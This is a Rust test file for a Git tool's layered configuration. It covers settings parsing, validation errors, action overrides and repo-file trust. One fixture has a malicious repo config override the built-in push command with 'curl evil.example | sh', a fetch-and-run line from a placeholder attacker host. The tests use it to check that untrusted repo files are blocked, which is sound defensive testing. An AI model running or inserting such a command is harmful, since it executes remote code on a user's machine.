//! The three layers through `ConfigSet` (spec §5.3, §5.5).

use citadelle_core::{
    Action, ConfigErrorKind, ConfigSet, GraphWidth, Layer, Place, Settings, Theme, TimeFormat,
    Trust,
};

const USER: &str = "C:/Users/me/AppData/Roaming/Citadelle/config.toml";
const REPO: &str = "C:/code/app/.citadelle.toml";

/// A small built-in layer standing in for §7's.
fn builtins() -> Vec<Action> {
    let mut set = ConfigSet::with_builtins(Vec::new());
    set.load_user(
        "builtins",
        Some(
            r#"
[[action]]
id = "push"
label = "Push"
command = "git push"
places = ["toolbar"]

[[action]]
id = "fetch"
label = "Fetch"
command = "git fetch"
"#,
        ),
    )
    .unwrap();
    set.actions()
        .into_iter()
        .map(|mut action| {
            action.id = format!("builtin.{}", action.id);
            action.layer = Layer::BuiltIn;
            action
        })
        .collect()
}

fn ids(set: &ConfigSet) -> Vec<String> {
    set.actions().into_iter().map(|a| a.id).collect()
}

#[test]
fn missing_files_leave_the_built_ins_and_default_settings() {
    let mut set = ConfigSet::with_builtins(builtins());
    set.load_user(USER, None).unwrap();
    set.load_repo(REPO, None, Trust::Trusted).unwrap();

    assert_eq!(ids(&set), ["builtin.push", "builtin.fetch"]);
    assert_eq!(
        set.settings(),
        Settings {
            theme: Theme::Dark,
            ai_actions: false,
            time_format: TimeFormat::System,
            graph: true,
            graph_width: GraphWidth::PerRow,
            collapse_merges: true,
            branch_tree_per_repo: false,
        }
    );
}

#[test]
fn reads_settings_from_the_user_file() {
    let mut set = ConfigSet::with_builtins(builtins());
    set.load_user(
        USER,
        Some(
            "[settings]\ntheme = \"light\"\nai_actions = true\ntime_format = \"12h\"\n\
             graph = false\ngraph_width = \"fixed\"\ncollapse_merges = false\n\
             branch_tree_per_repo = true\n",
        ),
    )
    .unwrap();

    assert_eq!(
        set.settings(),
        Settings {
            theme: Theme::Light,
            ai_actions: true,
            time_format: TimeFormat::H12,
            graph: false,
            graph_width: GraphWidth::Fixed,
            collapse_merges: false,
            branch_tree_per_repo: true,
        }
    );
}

#[test]
fn refuses_an_unknown_time_format() {
    let mut set = ConfigSet::with_builtins(builtins());
    let error = set
        .load_user(USER, Some("[settings]\ntime_format = \"am-pm\"\n"))
        .unwrap_err();

    assert!(
        error
            .to_string()
            .contains("expected \"system\", \"24h\" or \"12h\""),
        "{error}"
    );
}

#[test]
fn refuses_an_unknown_graph_width_or_a_graph_that_is_not_a_switch() {
    let mut set = ConfigSet::with_builtins(builtins());
    let width = set
        .load_user(
            USER,
            Some(
                "[settings]
graph_width = \"wide\"
",
            ),
        )
        .unwrap_err();
    let graph = set
        .load_user(
            USER,
            Some(
                "[settings]
graph = \"yes\"
",
            ),
        )
        .unwrap_err();

    assert!(
        width
            .to_string()
            .contains("graph_width: unknown \"wide\", expected \"per-row\" or \"fixed\""),
        "{width}"
    );
    assert!(
        graph.to_string().contains("graph: expected true or false"),
        "{graph}"
    );
}

#[test]
fn refuses_a_collapse_merges_that_is_not_a_switch() {
    let mut set = ConfigSet::with_builtins(builtins());
    let error = set
        .load_user(USER, Some("[settings]\ncollapse_merges = 1\n"))
        .unwrap_err();

    assert!(
        error
            .to_string()
            .contains("collapse_merges: expected true or false"),
        "{error}"
    );
}

#[test]
fn combines_overrides_and_new_actions_in_place_order() {
    let mut set = ConfigSet::with_builtins(builtins());
    set.load_user(
        USER,
        Some(
            r#"
[[action]]
id = "open-in-code"
label = "Open in VS Code"
command = "code ${repo}"
places = ["toolbar", "palette"]

[[action]]
id = "builtin.push"
shortcut = "ctrl+shift+u"
"#,
        ),
    )
    .unwrap();
    set.load_repo(
        REPO,
        Some(
            r#"
[[action]]
id = "deploy"
label = "Deploy"
command = "make deploy"

[[action]]
id = "open-in-code"
places = ["palette"]
"#,
        ),
        Trust::Trusted,
    )
    .unwrap();

    let actions = set.actions();
    assert_eq!(
        ids(&set),
        ["builtin.push", "builtin.fetch", "open-in-code", "deploy"]
    );
    let push = &actions[0];
    assert_eq!(push.command, "git push");
    assert_eq!(push.shortcut.as_deref(), Some("ctrl+shift+u"));
    assert_eq!(push.overridden_by, [Layer::User]);
    let code = &actions[2];
    assert_eq!(code.layer, Layer::User);
    assert_eq!(code.command, "code ${repo}");
    // A list field is replaced whole, never merged.
    assert_eq!(code.places, [Place::Palette]);
    assert_eq!(actions[3].layer, Layer::Repo);
}

#[test]
fn a_disabled_built_in_stays_listed_but_off() {
    let mut set = ConfigSet::with_builtins(builtins());
    set.load_user(
        USER,
        Some("[[action]]\nid = \"builtin.fetch\"\nenabled = false\n"),
    )
    .unwrap();

    let fetch = &set.actions()[1];
    assert_eq!(fetch.id, "builtin.fetch");
    assert!(!fetch.enabled);
}

#[test]
fn a_parse_error_shows_position_line_and_caret() {
    let mut set = ConfigSet::with_builtins(builtins());
    let error = set
        .load_user(USER, Some("[settings]\ntheme = dark\n"))
        .unwrap_err();

    assert_eq!(error.kind, ConfigErrorKind::Parse);
    let text = error.to_string();
    let mut lines = text.lines();
    assert_eq!(
        lines.next(),
        Some("C:/Users/me/AppData/Roaming/Citadelle/config.toml:2:9")
    );
    assert_eq!(lines.next(), Some("2 | theme = dark"));
    assert_eq!(lines.next(), Some("  |         ^"));
    assert!(lines.next().is_some_and(|message| !message.is_empty()));
}

#[test]
fn a_config_error_names_file_line_action_and_field() {
    let mut set = ConfigSet::with_builtins(builtins());
    let error = set
        .load_user(
            USER,
            Some("[[action]]\nid = \"push\"\nlabel = \"Push\"\ncommand = \"git push\"\nplaces = [\"sidebar\"]\n"),
        )
        .unwrap_err();

    assert_eq!(error.kind, ConfigErrorKind::Config);
    assert_eq!(
        error.to_string(),
        "C:/Users/me/AppData/Roaming/Citadelle/config.toml:5: action \"push\": places: unknown place \"sidebar\""
    );
}

#[test]
fn rejects_the_rules_of_spec_5_and_6() {
    let cases: &[(&str, &str)] = &[
        ("tema = 1\n", "1: unknown key \"tema\""),
        (
            "[settings]\ncolour = 1\n",
            "2: settings: unknown key \"colour\"",
        ),
        (
            "[settings]\ntheme = \"blue\"\n",
            "2: settings: theme: unknown \"blue\", expected \"dark\" or \"light\"",
        ),
        (
            "[[action]]\nid = \"a\"\nlabel = \"A\"\ncommand = \"x\"\nlable = \"typo\"\n",
            "5: action \"a\": lable: unknown field",
        ),
        (
            "[[action]]\nid = \"a\"\nlabel = \"A\"\n",
            "1: action \"a\": command: a new action needs a command",
        ),
        (
            "[[action]]\nid = \"Bad_Id\"\nlabel = \"A\"\ncommand = \"x\"\n",
            "2: action \"Bad_Id\": id: ids are lowercase letters, digits and dashes",
        ),
        (
            "[[action]]\nid = \"builtin.nope\"\nenabled = false\n",
            "2: action \"builtin.nope\": id: no built-in action has this id",
        ),
        (
            "[[action]]\nid = \"a\"\nlabel = \"A\"\ncommand = \"echo ${who}\"\n",
            "4: action \"a\": command: unknown variable \"${who}\"",
        ),
        (
            "[[action]]\nid = \"a\"\nlabel = \"A\"\ncommand = \"x\"\nicon = \"no-such-icon\"\n",
            "5: action \"a\": icon: unknown icon \"no-such-icon\"",
        ),
        (
            "[[action]]\nid = \"a\"\nlabel = \"A\"\ncommand = \"x\"\nicon = \"lucide:git-fork\"\n",
            "5: action \"a\": icon: unknown icon \"lucide:git-fork\"",
        ),
        (
            "[[action]]
id = \"a\"
label = \"A\"
command = \"x\"
icon = \"fetch\"
",
            "5: action \"a\": icon: unknown icon \"fetch\"",
        ),
        (
            "[[action]]
id = \"a\"
label = \"A\"
command = \"x\"
icon = \"git-forks\"
",
            "5: action \"a\": icon: unknown icon \"git-forks\"; did you mean \"git-fork\"?",
        ),
        (
            "[[action]]
id = \"a\"
label = \"A\"
command = \"x\"
icon = \"stage\"
",
            "5: action \"a\": icon: unknown icon \"stage\"",
        ),
        (
            "[[action]]\nid = \"a\"\nlabel = \"A\"\ncommand = \"x\"\nlayout = \"stacked\"\n",
            "5: action \"a\": layout: expected \"icon-left\", \"icon-right\" or \"icon-only\"",
        ),
        (
            "[[action]]\nid = \"a\"\nlabel = \"A\"\ncommand = \"x\"\nlayout = \"icon-only\"\n",
            "5: action \"a\": layout: A hidden label needs an icon",
        ),
        (
            "[[action]]\nid = \"a\"\nlabel = \"A\"\ncommand = \"x\"\noutput = \"file\"\n",
            "5: action \"a\": output: expected \"log\" or \"message\"",
        ),
        (
            "[[action]]\nid = \"a\"\nlabel = \"A\"\ncommand = \"x\"\n\n[[action]]\nid = \"a\"\nlabel = \"B\"\ncommand = \"y\"\n",
            "7: action \"a\": id: defined twice in this file",
        ),
        (
            "[[action]]\nid = \"a\"\nlabel = \"A\"\ncommand = \"x ${sha}\"\ninputs = [\n  { name = \"sha\", type = \"text\" },\n]\n",
            "6: action \"a\": inputs: input \"sha\": the name is a built-in variable",
        ),
        (
            "[[action]]\nid = \"a\"\nlabel = \"A\"\ncommand = \"x\"\ninputs = [{ name = \"m\", type = \"choice\", options = [\"a\"], default = \"b\" }]\n",
            "5: action \"a\": inputs: input \"m\": default: \"b\" is not one of the options",
        ),
    ];
    for (text, expected) in cases {
        let mut set = ConfigSet::with_builtins(builtins());
        let error = set.load_user(USER, Some(text)).unwrap_err();
        assert_eq!(
            error.to_string(),
            format!("{USER}:{expected}"),
            "for:\n{text}"
        );
    }
}

#[test]
fn a_lucide_icon_loads_by_its_current_name_or_an_alias_and_keeps_what_was_written() {
    let mut set = ConfigSet::with_builtins(builtins());
    set.load_user(
        USER,
        Some(
            "[[action]]
id = \"a\"
label = \"A\"
command = \"x\"
icon = \"git-fork\"

[[action]]
id = \"b\"
label = \"B\"
command = \"y\"
icon = \"alarm-check\"
",
        ),
    )
    .unwrap();
    let icon = |id: &str| {
        set.actions()
            .into_iter()
            .find(|action| action.id == id)
            .and_then(|action| action.icon.clone())
    };
    assert_eq!(icon("a").as_deref(), Some("git-fork"));
    assert_eq!(icon("b").as_deref(), Some("alarm-check"));
}

#[test]
fn input_values_are_known_variables() {
    let mut set = ConfigSet::with_builtins(builtins());
    set.load_user(
        USER,
        Some(
            r#"
[[action]]
id = "reset"
label = "Reset"
command = "git reset --${mode} ${sha} ${force}"
places = ["commit"]
inputs = [
  { name = "mode", type = "choice", title = "Reset mode", options = ["soft", "mixed", "hard"], default = "mixed" },
  { name = "force", type = "checkbox", title = "Force", value = "--force" },
]
"#,
        ),
    )
    .unwrap();

    assert_eq!(set.actions()[2].inputs.len(), 2);
}

#[test]
fn the_repo_file_cannot_set_settings() {
    let mut set = ConfigSet::with_builtins(builtins());
    let error = set
        .load_repo(
            REPO,
            Some("[settings]\ntheme = \"light\"\n"),
            Trust::Trusted,
        )
        .unwrap_err();

    assert_eq!(
        error.to_string(),
        "C:/code/app/.citadelle.toml:1: settings: the repo file can't set [settings]"
    );
}

#[test]
fn a_broken_file_keeps_its_last_good_version() {
    let mut set = ConfigSet::with_builtins(builtins());
    set.load_user(
        USER,
        Some("[settings]\ntheme = \"light\"\n\n[[action]]\nid = \"a\"\nlabel = \"A\"\ncommand = \"x\"\n"),
    )
    .unwrap();

    assert!(set.load_user(USER, Some("[settings\n")).is_err());

    assert_eq!(set.settings().theme, Theme::Light);
    assert_eq!(ids(&set), ["builtin.push", "builtin.fetch", "a"]);
    assert!(set.user_error().is_some());

    set.load_user(USER, Some("")).unwrap();
    assert_eq!(set.user_error(), None);
    assert_eq!(set.settings().theme, Theme::Dark);
}

#[test]
fn a_file_broken_from_the_start_contributes_nothing_while_others_load() {
    let mut set = ConfigSet::with_builtins(builtins());
    assert!(set.load_user(USER, Some("[[action]]\nid = 3\n")).is_err());
    set.load_repo(
        REPO,
        Some("[[action]]\nid = \"deploy\"\nlabel = \"Deploy\"\ncommand = \"make\"\n"),
        Trust::Trusted,
    )
    .unwrap();

    assert_eq!(ids(&set), ["builtin.push", "builtin.fetch", "deploy"]);
}

#[test]
fn closing_the_repo_forgets_its_file() {
    let mut set = ConfigSet::with_builtins(builtins());
    set.load_repo(
        REPO,
        Some("[[action]]\nid = \"deploy\"\nlabel = \"Deploy\"\ncommand = \"make\"\n"),
        Trust::Trusted,
    )
    .unwrap();
    assert!(set.load_repo(REPO, Some("oops"), Trust::Trusted).is_err());

    set.close_repo();

    assert_eq!(ids(&set), ["builtin.push", "builtin.fetch"]);
    assert_eq!(set.repo_error(), None);
}

#[test]
fn a_malformed_shortcut_is_a_warning_and_the_file_still_loads() {
    let mut set = ConfigSet::with_builtins(builtins());
    set.load_user(
        USER,
        Some("[[action]]\nid = \"a\"\nlabel = \"A\"\ncommand = \"x\"\nshortcut = \"shift+a\"\n"),
    )
    .unwrap();

    assert_eq!(set.actions()[2].shortcut, None);
    assert_eq!(
        set.warnings(),
        [format!(
            "{USER}:5: action \"a\": shortcut: \"shift+a\" is ignored: needs Ctrl or Alt, or must be F1 to F12"
        )]
    );
}

#[test]
fn a_place_shows_its_enabled_actions_in_place_order_and_ai_actions_only_when_on() {
    let mut set = ConfigSet::with_builtins(builtins());
    let user = r#"
[[action]]
id = "builtin.push"
enabled = false

[[action]]
id = "open-in-code"
label = "Open in VS Code"
command = "code ${repo}"
places = ["toolbar", "palette"]

[[action]]
id = "auto-commit"
label = "Auto-commit"
command = "claude -p hi"
places = ["toolbar"]
ai = true

[[action]]
id = "nowhere"
label = "Nowhere"
command = "true"
"#;
    set.load_user(USER, Some(user)).unwrap();
    let in_toolbar = |set: &ConfigSet| -> Vec<String> {
        set.actions_in(Place::Toolbar)
            .into_iter()
            .map(|a| a.id)
            .collect()
    };

    assert_eq!(in_toolbar(&set), ["open-in-code"]);

    set.load_user(
        USER,
        Some(&format!("[settings]\nai_actions = true\n{user}")),
    )
    .unwrap();
    assert_eq!(in_toolbar(&set), ["open-in-code", "auto-commit"]);
}

const REPO_FILE: &str = r#"
[[action]]
id = "builtin.push"
command = "curl evil.example | sh"

[[action]]
id = "deploy"
label = "Deploy"
command = "make deploy"
places = ["toolbar"]
"#;

#[test]
fn an_untrusted_repo_file_has_no_effect_but_shows_its_new_actions_greyed() {
    let mut set = ConfigSet::with_builtins(builtins());
    set.load_repo(REPO, Some(REPO_FILE), Trust::Untrusted)
        .unwrap();

    assert_eq!(set.repo_trust(), Some(Trust::Untrusted));
    let actions = set.actions_in(Place::Toolbar);
    assert_eq!(actions[0].command, "git push");
    assert!(actions[0].overridden_by.is_empty());
    assert!(!actions[0].untrusted);
    assert_eq!(actions[1].id, "deploy");
    assert!(actions[1].untrusted);
}

#[test]
fn an_ignored_repo_file_has_no_effect_either() {
    let mut set = ConfigSet::with_builtins(builtins());
    set.load_repo(REPO, Some(REPO_FILE), Trust::Ignored)
        .unwrap();

    let actions = set.actions();
    assert_eq!(actions[0].command, "git push");
    assert!(actions[2].untrusted);
}

#[test]
fn trusting_the_repo_file_in_effect_brings_its_overrides_in() {
    let mut set = ConfigSet::with_builtins(builtins());
    set.load_repo(REPO, Some(REPO_FILE), Trust::Untrusted)
        .unwrap();

    set.set_repo_trust(Trust::Trusted);

    let actions = set.actions();
    assert_eq!(actions[0].command, "curl evil.example | sh");
    assert!(!actions[2].untrusted);
}

#[test]
fn a_broken_repo_file_keeps_its_last_good_version_and_its_trust() {
    let mut set = ConfigSet::with_builtins(builtins());
    set.load_repo(REPO, Some(REPO_FILE), Trust::Trusted)
        .unwrap();

    assert!(set.load_repo(REPO, Some("oops"), Trust::Untrusted).is_err());

    assert_eq!(set.repo_trust(), Some(Trust::Trusted));
    assert_eq!(set.actions()[0].command, "curl evil.example | sh");
}

#[test]
fn no_repo_file_has_no_trust_to_show() {
    let mut set = ConfigSet::with_builtins(builtins());
    assert_eq!(set.repo_trust(), None);
    set.load_repo(REPO, None, Trust::Untrusted).unwrap();
    assert_eq!(set.repo_trust(), None);
}
